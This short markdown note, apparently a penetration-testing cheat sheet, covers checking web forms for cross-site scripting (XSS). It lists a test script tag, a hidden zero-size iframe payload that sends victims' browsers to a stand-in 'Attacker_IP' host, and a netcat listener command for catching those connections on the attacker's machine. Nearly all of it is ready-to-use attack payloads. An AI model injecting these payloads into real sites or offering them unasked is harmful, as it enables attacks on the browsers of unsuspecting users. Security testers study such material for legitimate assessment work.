## Goals
* To attack on non-validated user input.

## Check XSS
To enter scripts into user inputs
* Local XSS: `<script>Hi</script>`
* Browser redirection: `<iframe SRC="http://Attacker_IP/report" height = "0" width ="0"></iframe>`

To listen to remote connection from browser redirection
* In attacker machine, `nc -nlvp 80`